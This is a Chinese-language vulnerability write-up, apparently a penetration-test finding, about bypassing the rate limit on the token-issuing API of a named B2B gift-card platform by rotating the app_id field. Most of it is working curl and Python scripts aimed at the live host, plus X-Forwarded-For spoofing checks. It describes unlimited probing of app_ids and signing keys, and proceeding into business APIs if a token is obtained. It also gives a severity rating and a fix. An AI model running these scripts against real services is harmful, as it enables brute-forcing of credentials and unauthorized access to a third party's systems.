# b2b.hctopup.com POST /api/v1/token：限速分桶键 = 请求体 app_id，轮换即无限

## 一、前置条件
- 目标为 B2B 批发/礼品卡平台 API，token 签发端点 `POST /api/v1/token`，JSON body `{"app_id","timestamp","nonce","sign"}`，服务端对 app_id + sign 做签名/凭据校验。
- 匿名即可，无需任何账号、app_id 或密钥。
- 厂商文档自述限速：`Rate Limit: Maximum 5 requests per 60 seconds for the same app_id` —— 这句话本身就说明配额挂在客户端可控字段上。
- 全部请求直连：curl 加 `--noproxy '*'`；python 用 `requests` + `trust_env=False`（走代理会引入出口 IP 变量并可能改写报文）。

## 二、三步判定（每步都要留回显）

### 0) 基线：固定 app_id 连发，确定配额边界
```bash
H=https://b2b.hctopup.com
SIGN=$(printf 'a%.0s' {1..64})
for i in $(seq 1 12); do
  curl -sk --noproxy '*' -o /dev/null -w '%{http_code} ' -X POST "$H/api/v1/token" \
    -H 'Content-Type: application/json' \
    --data-binary "{\"app_id\":\"m1abcdefgh\",\"timestamp\":1794260000,\"nonce\":\"n$i\",\"sign\":\"$SIGN\"}"
  sleep 0.15
done; echo
```
期望：`422 422 422 422 422 429 429 429 429 429 429 429`
- 第 1~5 发 422 → `{"status":"fail","message":"Incorrect authorization information","data":401}`（已进入正常签名校验）
- 第 6 发起 429 → `{"status":"fail","message":"The access frequency has exceeded the limit","data":null}`

把间隔放大到 1.2s（8.3 次/分钟，理论上未超 60s 窗口）结果不变 ⇒ 固定窗口 5 次上限，不是平滑每秒限速。

### 1) 主判据：换一个全新随机 app_id，配额立刻归零
```bash
curl -sk --noproxy '*' -X POST "$H/api/v1/token" -H 'Content-Type: application/json' \
  --data-binary '{"app_id":"rot93847","timestamp":1794260000,"nonce":"n","sign":"<64 位 hex>"}'
# 期望 422（而不是继承上一个 app_id 的 429）
```

### 2) 终局确证：20 发全部轮换 app_id
```python
# python3 + requests（trust_env=False 直连）
import random, string, requests
H = "https://b2b.hctopup.com/api/v1/token"
s = requests.Session(); s.trust_env = False
codes = []
for i in range(20):
    body = {"app_id": "rot" + "".join(random.choices(string.ascii_lowercase + string.digits, k=8)),
            "timestamp": 1794260000, "nonce": f"n{i}", "sign": "a" * 64}
    codes.append(s.post(H, json=body, timeout=20).status_code)
print(codes)                                  # 实测 ['422'] * 20
print(codes.count(422), codes.count(429))     # 20 0
```
判据：20/20 均为 422、0 次 429 ⇒ 分桶键完全由验证者控制，端点实际无任何速率约束。

## 三、排除其他分桶维度（关键反证，别把 IP/入口当成原因）
| 变量组合 | 观察 |
|---|---|
| 轮换 `X-Forwarded-For: 203.0.113.10~17` + 固定 app_id | `422×5, 429×3`（与不设 XFF 完全一致）⇒ 分桶不依赖 IP，XFF 也改不了配额上限 |
| 固定 XFF + 固定 app_id | `422×5, 429×3`，同上 |
| 三个入口：业务域名 / 文档声明的生产 API 域名 / 源站 IP | 行为逐条一致 ⇒ 同一后端、同一计数器 |
| 同一 app_id 60 秒内重试 | 仍 429（429/421ms、429/409ms、429/524ms）⇒ 窗口确实在计时，只是键可换 |

## 四、证伪条件（任一成立即本条不成立）
1. 换一个从未出现过的随机 app_id 后，首个请求即返回 429；
2. 20 次轮换中出现任意一次 429；
3. 轮换 XFF / 换入口能改变配额，而换 app_id 不能。

实测 20/20 全为 422、0 次 429，上述三条均不成立 ⇒ 绕过成立。

## 五、影响与定级
- 该端点是 token 签发环节唯一的反自动化控制，绕过成本 = 一次字符串替换。效果：可对 app_id 枚举、签名/凭据校验做不限量的持续探测，并为针对 HMAC 密钥的离线/在线强度验证敞开通道。
- 本轮未取得 Bearer，故不升级为 critical；缺陷本身稳定可复现，定 **medium**。

## 六、失败时的常见原因
- **一直 422 但文案不同**：路径或方法不对（必须 `POST` + `Content-Type: application/json`），或该部署未启用此端点。
- **换了 app_id 仍 429**：分桶键已被改为 IP/全局（即已修复）；改用 XFF 轮换或换出口做交叉验证，若仍 429 则本条被证伪。
- **直接 200 且返回 token**：说明提交的 app_id/sign 真实有效，已越过漏洞面，直接进业务接口。
- **状态码混淆**：422 与 429 必须看 body 的 `message` 区分（`Incorrect authorization information` vs `The access frequency has exceeded the limit`）。
- **代理干扰**：经 mitm 代理可能被改写 body 或复用出口，导致「固定 app_id 也永远 422」，出现假阴性。

## 七、修复建议
分桶键改为不可由客户端控制且不可无限生成的维度（源 IP + app_id 双键、或对同一 IP/同一账号全局计数），并对所有 app_id 施加端点级全域速率上限。